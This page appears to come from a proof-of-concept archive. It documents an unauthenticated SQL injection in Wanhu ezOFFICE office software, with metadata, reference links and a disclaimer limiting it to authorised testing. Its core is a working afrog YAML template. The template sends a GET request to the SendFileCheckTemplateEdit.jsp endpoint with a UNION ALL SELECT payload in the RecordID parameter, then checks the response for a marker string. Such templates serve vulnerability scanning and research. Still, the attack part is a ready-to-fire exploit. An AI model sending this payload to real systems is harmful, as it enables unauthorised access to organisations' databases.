---
title: 'wanhu-oa-ezoffice-sql-inject: 万户 ezoffice 前台sql注入'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户ezoffice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-ezoffice-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/6AFBIoUSdgS-YKmHeuCxg8jNGXUJaEoIdAdiqK-cYLF7sG7PAImM5X29Y9P8UWUmjKp3r3sF5m_SFGbTyi7IY7t2LY2ZRj9uCkDok9j9qQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2443508
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://www.cnblogs.com/pursue-security/p/17764549.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2480075.html
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-091263
- https://mrxn.net/jswz/defaultroot-ezOFFICE-ajax_checkUserNum-sqli.html
- https://mrxn.net/jswz/defaultroot-ezOFFICE-selectPopTable-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7%20ezOFFICE%20DocumentHistory.jsp%20SQL%E6%B3%A8%E5%85%A5.md
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezoffice%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0SignatureEditFrm%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.sentinelone.com/vulnerability-database/cve-2024-1012/
---

# wanhu-oa-ezoffice-sql-inject: 万户 ezoffice 前台sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6AFBIoUSdgS-YKmHeuCxg8jNGXUJaEoIdAdiqK-cYLF7sG7PAImM5X29Y9P8UWUmjKp3r3sF5m_SFGbTyi7IY7t2LY2ZRj9uCkDok9j9qQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户ezoffice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-ezoffice-sql-inject

info:
  name: 万户 ezoffice 前台sql注入
  author: jijue
  severity: high
  verified: true
  description: |
    app="万户网络-ezOFFICE"
  
rules:
  r0:
    request:
      method: GET
      path: /defaultroot/public/iWebOfficeSign/Template/SendFileCheckTemplateEdit.jsp;xc?RecordID=1%27%20UNION%20ALL%20SELECT%20NULL,CHR(113)||CHR(120)||CHR(98)||CHR(120)||CHR(113)||CHR(77)||CHR(88)||CHR(81)||CHR(102)||CHR(83)||CHR(76)||CHR(115)||CHR(74)||CHR(101)||CHR(116)||CHR(114)||CHR(84)||CHR(119)||CHR(120)||CHR(68)||CHR(117)||CHR(118)||CHR(68)||CHR(68)||CHR(74)||CHR(88)||CHR(108)||CHR(107)||CHR(112)||CHR(76)||CHR(84)||CHR(110)||CHR(77)||CHR(116)||CHR(72)||CHR(66)||CHR(107)||CHR(86)||CHR(107)||CHR(121)||CHR(88)||CHR(72)||CHR(107)||CHR(113)||CHR(72)||CHR(113)||CHR(98)||CHR(120)||CHR(113)||CHR(113),NULL,NULL,NULL,NULL%20FROM%20DUAL--%20oefB%20---
    expression: response.status == 200 && response.body.bcontains(b'qxbxqMXQfSLsJetrTwxDuvDDJXlkpLTnMtHBkVkyXHkqHqbxqq')
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-ezoffice-sql-inject-万户-ezoffice-前台sql注入.yaml`](../../pocs/2025/2025_wanhu-oa-ezoffice-sql-inject-万户-ezoffice-前台sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-ezoffice-sql-inject.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2443508
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://www.cnblogs.com/pursue-security/p/17764549.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2480075.html
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-091263
- https://mrxn.net/jswz/defaultroot-ezOFFICE-ajax_checkUserNum-sqli.html
- https://mrxn.net/jswz/defaultroot-ezOFFICE-selectPopTable-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7%20ezOFFICE%20DocumentHistory.jsp%20SQL%E6%B3%A8%E5%85%A5.md
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezoffice%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0SignatureEditFrm%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.sentinelone.com/vulnerability-database/cve-2024-1012/
